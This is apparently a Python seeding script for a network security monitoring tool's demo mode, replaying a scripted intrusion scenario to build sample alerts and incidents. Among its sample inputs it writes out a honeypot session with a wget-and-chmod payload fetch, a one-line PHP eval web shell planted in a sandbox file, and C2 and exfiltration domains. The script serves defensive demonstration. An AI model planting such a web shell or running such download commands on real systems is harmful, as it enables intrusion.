"""Demo Mode dataset. Every record is stored with origin='demo'.

The seed does not hand-write incidents: it replays a scripted sequence of
security events through the real event bus, so the correlation engine builds
the incidents exactly as it would in Live Mode. Audits, IoCs, FIM and AI
predictions are also produced by the real analyzers on sample inputs.
"""
from __future__ import annotations

import datetime as dt
import shutil
from datetime import datetime, timedelta, timezone

import numpy as np
from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID
from sqlalchemy import delete, select
from sqlalchemy.orm import Session

from app.core.config import BASE_DIR
from app.core.logging import get_logger, log
from app.ml.datasets.generator import _rows
from app.models import (AIPrediction, ARPEvent, Asset, AssetHistory, AssetLink, DNSEvent, FIMEvent, FIMPath,
                        HoneypotSession, Incident, IncidentNote, IoC, MLModel, NetworkScan, Port, Report,
                        SecurityAlert, SecurityAudit, Service, SyslogMessage, TrafficEvent, TrafficSample)
from app.services.ai_detection.service import active_bundle, score_rows, train_and_register
from app.services.events import emit_alert
from app.services.honeypot.service import record_session
from app.services.ioc_extractor.service import ingest_text
from app.services.risk_engine.engine import refresh_asset_risks
from app.services.security_audit.headers import analyze_headers
from app.services.security_audit.password_policy import simulate
from app.services.security_audit.tls import analyze_certificate, score_tls

logger = get_logger("demo")
O = "demo"
ATTACKER_MAC = "dc:a6:32:7e:41:09"

# ip, label, hostname, type, mac, vendor, os, parent_ip, ports, authorized
NETWORK = [
    ("10.10.0.1", "Core router", "core-rtr-01.corp.demo", "router", "00:1e:13:aa:01:01", "Cisco", "IOS XE 17.9", None, [(22, "ssh", "OpenSSH", "8.0"), (161, "snmp", None, None)], True),
    ("10.10.0.2", "Edge firewall", "edge-fw-01.corp.demo", "firewall", "70:4c:a5:12:00:02", "Fortinet", "FortiOS 7.4", "10.10.0.1", [(443, "https", "FortiGate admin", None)], True),
    ("10.10.1.1", "Core switch A", "sw-core-a.corp.demo", "switch", "00:1e:13:aa:11:01", "Cisco", "NX-OS", "10.10.0.1", [(22, "ssh", None, None)], True),
    ("10.10.2.1", "Access switch B", "sw-access-b.corp.demo", "switch", "00:1e:13:aa:21:01", "Cisco", "IOS", "10.10.0.1", [(22, "ssh", None, None)], True),
    ("10.10.1.10", "Web server", "web-01.corp.demo", "server", "00:50:56:a1:10:10", "VMware", "Ubuntu 22.04", "10.10.1.1", [(22, "ssh", "OpenSSH", "8.9p1"), (80, "http", "nginx", "1.24.0"), (443, "https", "nginx", "1.24.0")], True),
    ("10.10.1.11", "Database", "db-01.corp.demo", "server", "00:50:56:a1:10:11", "VMware", "Debian 12", "10.10.1.1", [(22, "ssh", "OpenSSH", "9.2p1"), (5432, "postgresql", "PostgreSQL", "15.4")], True),
    ("10.10.1.12", "File server", "files-01.corp.demo", "server", "00:50:56:a1:10:12", "VMware", "Windows Server 2019", "10.10.1.1", [(21, "ftp", "Microsoft ftpd", None), (445, "smb", None, None), (3389, "rdp", None, None)], True),
    ("10.10.1.13", "Mail server", "mail-01.corp.demo", "server", "00:50:56:a1:10:13", "VMware", "Debian 12", "10.10.1.1", [(25, "smtp", "Postfix", None), (587, "submission", "Postfix", None), (993, "imaps", "Dovecot", None)], True),
    ("10.10.1.20", "Build VM", "vm-build-01.corp.demo", "vm", "08:00:27:3c:20:20", "VirtualBox", "Ubuntu 24.04", "10.10.1.1", [(22, "ssh", "OpenSSH", "9.6p1"), (8080, "http-proxy", "Jenkins", "2.440")], True),
    ("10.10.1.21", "Kubernetes node", "vm-k8s-01.corp.demo", "vm", "52:54:00:4a:21:21", "QEMU/KVM", "Talos 1.7", "10.10.1.1", [(6443, "kubernetes-api", None, None), (10250, "kubelet", None, None)], True),
    ("10.10.1.22", "Monitoring VM", "vm-mon-01.corp.demo", "vm", "52:54:00:4a:22:22", "QEMU/KVM", "Rocky 9", "10.10.1.1", [(3000, "grafana", "Grafana", "10.2"), (9090, "prometheus", None, None)], True),
    ("10.10.2.20", "Finance workstation", "ws-fin-01.corp.demo", "computer", "3c:22:fb:20:20:20", "Apple", "macOS 14", "10.10.2.1", [], True),
    ("10.10.2.21", "HR workstation", "ws-hr-02.corp.demo", "computer", "f4:8e:38:21:21:21", "Dell", "Windows 11", "10.10.2.1", [(135, "msrpc", None, None), (445, "smb", None, None)], True),
    ("10.10.2.22", "Developer workstation", "ws-dev-03.corp.demo", "computer", "f4:8e:38:22:22:22", "Dell", "Ubuntu 24.04", "10.10.2.1", [(22, "ssh", "OpenSSH", "9.6p1")], True),
    ("10.10.2.23", "Developer laptop", "lt-dev-04.corp.demo", "computer", "3c:22:fb:23:23:23", "Apple", "macOS 15", "10.10.2.1", [], True),
    ("10.10.2.24", "Operations workstation", "ws-ops-05.corp.demo", "computer", "f4:8e:38:24:24:24", "Dell", "Windows 11", "10.10.2.1", [(3389, "rdp", None, None)], True),
    ("10.10.3.30", "Lobby camera", "cam-lobby.iot.demo", "iot", "00:62:6e:30:30:30", "Hikvision", "embedded", "10.10.2.1", [(80, "http", "Hikvision web", None), (554, "rtsp", None, None)], True),
    ("10.10.3.31", "Thermostat", "thermo-2f.iot.demo", "iot", "18:b4:30:31:31:31", "Nest", "embedded", "10.10.2.1", [], True),
    ("10.10.3.32", "Printer 3F", "prn-3f.iot.demo", "iot", "00:00:48:32:32:32", "Epson", "embedded", "10.10.2.1", [(631, "ipp", None, None), (9100, "jetdirect", None, None), (23, "telnet", None, None)], True),
    ("10.10.3.40", None, None, "unknown", ATTACKER_MAC, "Raspberry Pi", None, "10.10.2.1", [(22, "ssh", "OpenSSH", "9.2p1"), (8081, "http", None, None)], False),
    ("52.18.44.10", "AWS API gateway", "api.corp-demo.aws", "cloud", None, "Amazon", None, "10.10.0.2", [(443, "https", "awselb", None)], True),
    ("20.50.2.33", "Azure backup vault", "backup.corp-demo.azure", "cloud", None, "Microsoft", None, "10.10.0.2", [(443, "https", None, None)], True),
]

DEMO_LOG = """\
2026-12-12T08:14:02Z fw01 ALLOW TCP 10.10.3.40:51544 -> 203.0.113.66:443 bytes=88231
2026-12-12T08:14:05Z proxy GET hxxp://c2-update-service[.]top/gate.php?id=7f31 from 10.10.3.40
2026-12-12T08:14:09Z dns query exfil-cdn.tk from 10.10.2.22
2026-12-12T08:15:11Z edr quarantined sample sha256=9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08 on ws-dev-03
2026-12-12T08:15:40Z mail from billing@invoice-portal.example to hr@corp.demo attachment md5=d41d8cd98f00b204e9800998ecf8427e
2026-12-12T08:16:02Z fw01 DENY UDP 198.51.100.23:53 -> 10.10.0.2:53
2026-12-12T08:16:30Z proxy GET https://updates.vendor-cdn.example/agent.msi from 10.10.2.24
"""


def _ago(minutes: float) -> datetime:
    return datetime.now(timezone.utc) - timedelta(minutes=minutes)


def clear_demo(db: Session) -> None:
    db.execute(delete(SecurityAlert).where(SecurityAlert.origin == O).execution_options(synchronize_session=False))
    for inc in db.scalars(select(Incident).where(Incident.origin == O)):
        db.delete(inc)
    for model in (AIPrediction, TrafficEvent, TrafficSample, DNSEvent, ARPEvent, SyslogMessage, SecurityAudit,
                  NetworkScan, HoneypotSession, IoC, FIMEvent, Report):
        db.execute(delete(model).where(model.origin == O))
    for fp in db.scalars(select(FIMPath).where(FIMPath.origin == O)):
        db.delete(fp)
    for a in db.scalars(select(Asset).where(Asset.origin == O)):
        db.delete(a)
    db.execute(delete(AssetLink).where(AssetLink.origin == O))
    db.commit()


def _self_signed(days_valid: int) -> bytes:
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "portal.corp.demo")])
    now = datetime.now(timezone.utc)
    cert = (x509.CertificateBuilder().subject_name(name).issuer_name(name).public_key(key.public_key())
            .serial_number(x509.random_serial_number()).not_valid_before(now - timedelta(days=350))
            .not_valid_after(now + timedelta(days=days_valid))
            .add_extension(x509.SubjectAlternativeName([x509.DNSName("portal.corp.demo")]), critical=False)
            .sign(key, hashes.SHA256()))
    return cert.public_bytes(serialization.Encoding.DER)


def seed_network(db: Session) -> dict[str, Asset]:
    by_ip: dict[str, Asset] = {}
    for ip, label, host, kind, mac, vendor, os_, parent, ports, auth in NETWORK:
        a = Asset(origin=O, ip=ip, label=label, hostname=host, device_type=kind, mac=mac, vendor=vendor, os_guess=os_,
                  status="normal", is_authorized=auth, first_seen=_ago(60 * 24 * 30 if auth else 96), last_seen=_ago(0.5))
        db.add(a)
        db.flush()
        by_ip[ip] = a
        for port, name, product, version in ports:
            p = Port(asset_id=a.id, port=port, protocol="tcp", state="open")
            p.service = Service(name=name, product=product, version=version,
                                banner=f"{product} {version}" if product and version else None)
            a.ports.append(p)
        db.add(AssetHistory(asset_id=a.id, event="discovered", ts=a.first_seen, details={"method": "arp+icmp"}))
    for ip, *_rest in NETWORK:
        parent = _rest[6]
        if parent:
            child = by_ip[ip]
            child.parent_id = by_ip[parent].id
            kind = "cloud" if child.device_type == "cloud" else ("virtual" if child.device_type == "vm" else "ethernet")
            db.add(AssetLink(origin=O, source_id=by_ip[parent].id, target_id=child.id, kind=kind,
                             bandwidth_mbps=10000 if child.device_type in ("switch", "firewall") else 1000))
    db.add(AssetLink(origin=O, source_id=by_ip["10.10.1.10"].id, target_id=by_ip["10.10.1.11"].id, kind="ethernet", bandwidth_mbps=1000))
    db.add(AssetLink(origin=O, source_id=by_ip["10.10.1.22"].id, target_id=by_ip["10.10.1.21"].id, kind="virtual", bandwidth_mbps=1000))
    db.add(NetworkScan(origin=O, kind="discovery", target="10.10.0.0/16", status="completed", started_at=_ago(97),
                       finished_at=_ago(96), hosts_found=len(NETWORK) - 2, params={"methods": ["ping", "arp"]},
                       result={"new": ["10.10.3.40"]}, requested_by="demo"))
    db.add(NetworkScan(origin=O, kind="port_scan", target="10.10.1.10", status="completed", started_at=_ago(300),
                       finished_at=_ago(299), hosts_found=1, params={"ports": "1-1024", "protocol": "tcp"},
                       result={"open": [22, 80, 443]}, requested_by="demo"))
    db.commit()
    return by_ip


def seed_audits(db: Session) -> None:
    hdr = analyze_headers("https://portal.corp.demo", {
        "Server": "nginx/1.24.0", "X-Powered-By": "PHP/8.1.2", "Content-Security-Policy": "default-src 'self' 'unsafe-inline'",
        "X-Content-Type-Options": "nosniff", "Strict-Transport-Security": "max-age=86400"},
        ["PHPSESSID=abc; path=/", "theme=dark; Secure; HttpOnly; SameSite=Lax"])
    tls = score_tls(analyze_certificate(_self_signed(12), "portal.corp.demo", "self-signed certificate"),
                    {"TLSv1.0": True, "TLSv1.1": True, "TLSv1.2": True, "TLSv1.3": False}, "TLSv1.2", "ECDHE-RSA-AES128-GCM-SHA256")
    pw = simulate([{"username": "svc-backup", "password": "Summer2026!"}, {"username": "jdoe", "password": "P@ssw0rd"},
                   {"username": "admin.ops", "password": "correct-horse-battery-staple-91"}],
                  "PasswordAuthentication yes\nPermitRootLogin yes\nMaxAuthTries 6\n", lockout_threshold=None)
    good = analyze_headers("https://api.corp-demo.aws", {
        "Content-Security-Policy": "default-src 'none'; frame-ancestors 'none'",
        "Strict-Transport-Security": "max-age=31536000; includeSubDomains", "X-Content-Type-Options": "nosniff",
        "Referrer-Policy": "no-referrer", "Permissions-Policy": "camera=()", "Cross-Origin-Opener-Policy": "same-origin"}, [])
    for kind, target, res, ago in (("headers", "https://portal.corp.demo", hdr, 180), ("tls", "portal.corp.demo:443", tls, 175),
                                   ("password_policy", "lab accounts (offline)", pw, 150), ("headers", "https://api.corp-demo.aws", good, 140)):
        c: dict[str, int] = {}
        for f in res["findings"]:
            c[f["severity"]] = c.get(f["severity"], 0) + 1
        db.add(SecurityAudit(origin=O, kind=kind, target=target, status="completed", started_at=_ago(ago),
                             finished_at=_ago(ago - 0.3), score=res["score"], grade=res["grade"], findings=res["findings"],
                             details=res["details"], requested_by="demo",
                             summary=f"Score {res['score']:.0f}/100 (grade {res['grade']}). "
                                     + (", ".join(f"{v} {k}" for k, v in sorted(c.items())) or "No findings") + "."))
    db.commit()
    emit_alert(db, origin=O, module="audit", event_type="tls_expiring", severity="high", ts=_ago(175),
               title="TLS certificate expiring: portal.corp.demo", description="12 days left; certificate is self-signed.",
               indicator="portal.corp.demo")


def seed_timeline(db: Session, a: dict[str, Asset]) -> None:
    """Scripted attack story replayed through the real event bus + correlation engine."""
    atk = "10.10.3.40"
    emit_alert(db, origin=O, module="syslog", event_type="syslog_critical", severity="high", ts=_ago(60 * 26),
               title="Critical syslog event on mail-01", description="postfix: possible intrusion: too many errors after RCPT",
               dst_ip="10.10.1.13")
    emit_alert(db, origin=O, module="discovery", event_type="new_device", severity="medium", ts=_ago(96),
               title=f"Unknown device appeared: {atk}", description=f"Device {atk} (MAC {ATTACKER_MAC}, Raspberry Pi) is not in the baseline inventory.",
               asset_id=a[atk].id, src_ip=atk, indicator=ATTACKER_MAC)
    emit_alert(db, origin=O, module="traffic", event_type="port_scan_detected", severity="medium", ts=_ago(92),
               title=f"Port scan from {atk}", description="412 SYN probes across 389 ports of 10.10.1.11 in 10s.",
               src_ip=atk, dst_ip="10.10.1.11")
    record_session("telnet", 2323, atk, 41872, [
        {"t": _ago(88).isoformat(), "dir": "in", "data": "login: root"},
        {"t": _ago(88).isoformat(), "dir": "in", "data": "password: ******** (len 8)"},
        {"t": _ago(88).isoformat(), "dir": "in", "data": "uname -a"},
        {"t": _ago(88).isoformat(), "dir": "in", "data": "wget http://203.0.113.66/x.sh -O /tmp/x.sh"},
        {"t": _ago(88).isoformat(), "dir": "in", "data": "chmod +x /tmp/x.sh"}], 142, O, ts=_ago(88))
    emit_alert(db, origin=O, module="dns", event_type="dns_suspicious", severity="high", ts=_ago(85),
               title=f"Suspicious DNS query from {atk}", description="Domain c2-update-service.top is on the local blocklist.",
               src_ip=atk, indicator="c2-update-service.top")
    ingest_text(db, DEMO_LOG, "demo proxy/firewall log", O, lookup=True, ts=_ago(84))
    emit_alert(db, origin=O, module="arp", event_type="arp_spoofing", severity="critical", ts=_ago(82),
               title="ARP spoofing detected for 10.10.0.1",
               description=f"IP 10.10.0.1 moved from 00:1e:13:aa:01:01 to {ATTACKER_MAC} — this is the gateway: likely man-in-the-middle.",
               src_ip="10.10.0.1", indicator=ATTACKER_MAC)
    db.add(ARPEvent(origin=O, ts=_ago(82), ip="10.10.0.1", mac=ATTACKER_MAC, previous_mac="00:1e:13:aa:01:01", op="reply",
                    suspicious=True, reason="Gateway IP moved to a different MAC"))
    # SYN flood against the web server from an external source
    emit_alert(db, origin=O, module="traffic", event_type="syn_flood", severity="high", ts=_ago(41),
               title="SYN flood against 10.10.1.10:443",
               description="4,812 SYNs in 10s from 37 source(s); only 3% of handshakes completed.",
               src_ip="185.199.110.23", dst_ip="10.10.1.10", indicator="10.10.1.10:443")
    # DNS tunneling from a developer workstation
    emit_alert(db, origin=O, module="dns", event_type="dns_tunneling", severity="high", ts=_ago(24),
               title="DNS tunneling pattern from 10.10.2.22",
               description="57 unique sub-domains of exfil-cdn.tk from 10.10.2.22 in 60s — DNS tunneling pattern.",
               src_ip="10.10.2.22", indicator="exfil-cdn.tk")
    for i in range(6):
        db.add(SyslogMessage(origin=O, ts=_ago(18 - i * 0.3), host="10.10.1.11", facility=4, severity=5,
                             message=f"sshd[2201{i}]: Failed password for invalid user oracle from 198.51.100.23 port 5{i}112 ssh2",
                             matched_rule="auth_failure"))
    emit_alert(db, origin=O, module="syslog", event_type="syslog_auth_failure", severity="medium", ts=_ago(16),
               title="Repeated authentication failures on 10.10.1.11",
               description="6 failures in 120s. Last: Failed password for invalid user oracle from 198.51.100.23",
               src_ip="198.51.100.23", dst_ip="10.10.1.11", indicator="10.10.1.11")
    emit_alert(db, origin=O, module="audit", event_type="weak_headers", severity="low", ts=_ago(179),
               title="Weak HTTP security headers: https://portal.corp.demo", description="Score 43/100.",
               indicator="https://portal.corp.demo")
    # resolved historic incident with analyst notes
    old = db.scalar(select(Incident).where(Incident.origin == O).order_by(Incident.created_at).limit(1))
    if old:
        old.status, old.assignee, old.resolved_at = "resolved", "k.bensaad", _ago(60 * 24)
        db.add(IncidentNote(incident_id=old.id, author="k.bensaad", kind="note", created_at=_ago(60 * 25),
                            body="Postfix errors traced to a misconfigured relay test from the monitoring VM."))
        db.add(IncidentNote(incident_id=old.id, author="k.bensaad", kind="status", created_at=_ago(60 * 24),
                            body="Status changed to resolved (false alarm caused by internal test)."))
    first_open = db.scalar(select(Incident).where(Incident.origin == O, Incident.status == "open")
                           .order_by(Incident.risk_score.desc()).limit(1))
    if first_open:
        first_open.status, first_open.assignee = "investigating", "k.bensaad"
        db.add(IncidentNote(incident_id=first_open.id, author="k.bensaad", kind="evidence", created_at=_ago(70),
                            body="Switch port Gi1/0/17 shows MAC dc:a6:32:7e:41:09 since 08:02. Device is not in CMDB.",
                            evidence_ref="switch sw-access-b, show mac address-table"))
    db.commit()


def seed_traffic_history(db: Session, a: dict[str, Asset]) -> None:
    rng = np.random.default_rng(7)
    now = datetime.now(timezone.utc)
    for i in range(120):  # last 60 minutes, every 30 s
        ts = now - timedelta(seconds=30 * (120 - i))
        base = 900 + 250 * np.sin(i / 14) + rng.normal(0, 40)
        spike = 2600 if 36 <= i <= 40 else 0  # the SYN flood window (~41 min ago)
        pps = max(50.0, base + spike)
        bpp = 620 if not spike else 90
        protos = {"TCP": int(pps * 0.68 + spike * 0.3), "UDP": int(pps * 0.17), "DNS": int(pps * 0.09 + (180 if 94 <= i <= 97 else 0)),
                  "ICMP": int(pps * 0.03), "ARP": int(pps * 0.03)}
        db.add(TrafficSample(origin=O, ts=ts, packets=int(pps * 30), bytes=int(pps * bpp * 30), pps=round(pps, 1),
                             bps=round(pps * bpp, 1), protocols=protos,
                             top_talkers=[{"ip": "10.10.1.10", "bytes": int(pps * 210 * 30)}, {"ip": "10.10.2.22", "bytes": int(pps * 90 * 30)}],
                             anomaly_score=0.92 if spike else None))
    queries = ["portal.corp.demo", "api.github.com", "outlook.office365.com", "updates.vendor-cdn.example",
               "registry.npmjs.org", "time.windows.com", "c2-update-service.top", "slack.com"]
    clients = ["10.10.2.20", "10.10.2.21", "10.10.2.22", "10.10.2.23", "10.10.2.24", "10.10.3.40"]
    for i in range(160):
        c = clients[i % len(clients)]
        q = queries[int(rng.integers(0, len(queries)))] if c != "10.10.3.40" else "c2-update-service.top"
        susp = q == "c2-update-service.top"
        db.add(DNSEvent(origin=O, ts=now - timedelta(seconds=int(rng.integers(30, 3600))), client_ip=c, query=q,
                        qtype="A", suspicious=susp, reason="Domain c2-update-service.top is on the local blocklist." if susp else None))
    for i in range(57):
        db.add(DNSEvent(origin=O, ts=now - timedelta(minutes=24, seconds=i), client_ip="10.10.2.22",
                        query=f"{rng.bytes(12).hex()}.exfil-cdn.tk", qtype="TXT", suspicious=True,
                        reason="High-entropy label — possible encoded data."))
    db.commit()


def seed_ai(db: Session, a: dict[str, Asset]) -> None:
    if active_bundle(db) is None:
        from app.services.demo.simulator import baseline_windows

        train_and_register(db, observed=baseline_windows(12), observed_source="demo network baseline (12 min of simulated normal traffic)")
    rng = np.random.default_rng(11)
    plan = [(ip, "workstation") for ip in ("10.10.2.20", "10.10.2.21", "10.10.2.23", "10.10.2.24")]
    plan += [(ip, "server") for ip in ("10.10.1.10", "10.10.1.11", "10.10.1.12", "10.10.1.13")]
    plan += [(ip, "iot") for ip in ("10.10.3.30", "10.10.3.31", "10.10.3.32")]
    now = datetime.now(timezone.utc)
    for minute in range(60, 0, -5):
        for ip, prof in plan:
            row = _rows(rng, 1, prof).iloc[0].to_dict()
            _store_prediction(db, a, ip, row, now - timedelta(minutes=minute))
    for ip, prof, ago in (("10.10.3.40", "port_scan", 91), ("10.10.1.10", "syn_flood", 40), ("10.10.2.22", "dns_tunnel", 23),
                          ("10.10.3.40", "beaconing", 79)):
        row = _rows(rng, 1, prof).iloc[0].to_dict()
        pred = _store_prediction(db, a, ip, row, now - timedelta(minutes=ago))
        if pred.is_anomaly:
            top = ", ".join(f"{e['label']} {e['direction']} baseline (z={e['z']})" for e in pred.explanation)
            emit_alert(db, origin=O, module="ai", event_type="ai_anomaly", severity="high" if pred.score >= 0.8 else "medium",
                       title=f"Anomalous traffic behaviour from {ip}",
                       description=f"Isolation Forest score {pred.score:.2f} (model {pred.model_version}). Top factors: {top}.",
                       asset_id=a[ip].id, src_ip=ip, ts=pred.ts, data={"prediction_id": pred.id, "explanation": pred.explanation})
    db.commit()


def _store_prediction(db, a, ip, row, ts) -> AIPrediction:
    keys = ("packets", "bytes", "connections", "syn", "ack", "dns_queries", "unique_dsts", "unique_dst_ports", "avg_duration_s")
    clean = {k: float(row[k]) for k in keys}
    ev = TrafficEvent(origin=O, ts=ts, asset_id=a[ip].id, host_ip=ip, window_s=60, protocols={},
                      **{k: (int(v) if k != "avg_duration_s" else v) for k, v in clean.items()})
    db.add(ev)
    db.flush()
    r = score_rows(db, [clean])[0]
    p = AIPrediction(origin=O, ts=ts, asset_id=a[ip].id, host_ip=ip, traffic_event_id=ev.id, score=r["normalized"],
                     is_anomaly=r["is_anomaly"], features=r["features"], explanation=r["explanation"],
                     model_version=r["model_version"])
    db.add(p)
    db.flush()
    return p


def seed_fim(db: Session) -> None:
    from app.services.file_integrity.service import check, create_baseline

    root = BASE_DIR / "fim_sandbox" / "demo-webroot"
    if root.exists():
        shutil.rmtree(root)
    (root / "config").mkdir(parents=True)
    (root / "index.html").write_text("<h1>Corp portal</h1>\n")
    (root / "login.php").write_text("<?php // demo login handler ?>\n")
    (root / "config" / "app.ini").write_text("[db]\nhost=10.10.1.11\n")
    (root / "robots.txt").write_text("User-agent: *\nDisallow: /admin\n")
    mp = FIMPath(origin=O, path=str(root), recursive=True)
    db.add(mp)
    db.commit()
    create_baseline(db, mp)
    (root / "login.php").write_text("<?php // demo login handler ?>\n<?php @eval($_POST['x']); ?>\n")
    (root / "config" / ".cache.php").write_text("<?php /* dropped file */ ?>\n")
    (root / "robots.txt").unlink()
    check(db, mp)


def seed_reports(db: Session) -> None:
    from app.services.reporting.service import save_report

    save_report(db, "executive", "pdf", O, "demo")
    save_report(db, "assets", "csv", O, "demo")


def seed_demo(db: Session, force: bool = False) -> bool:
    if not force and db.scalar(select(Asset.id).where(Asset.origin == O).limit(1)):
        return False
    t0 = datetime.now()
    clear_demo(db)
    assets = seed_network(db)
    seed_audits(db)
    seed_traffic_history(db, assets)
    seed_timeline(db, assets)
    seed_ai(db, assets)
    seed_fim(db)
    refresh_asset_risks(db, O)
    a = db.scalar(select(Asset).where(Asset.origin == O, Asset.ip == "10.10.3.40"))
    a.status = "critical"
    db.commit()
    seed_reports(db)
    log(logger, "demo data seeded", seconds=round((datetime.now() - t0).total_seconds(), 2),
        models=db.scalar(select(MLModel.version).where(MLModel.is_active.is_(True))))
    return True


__all__ = ["seed_demo", "clear_demo", "NETWORK", "ATTACKER_MAC", "dt"]
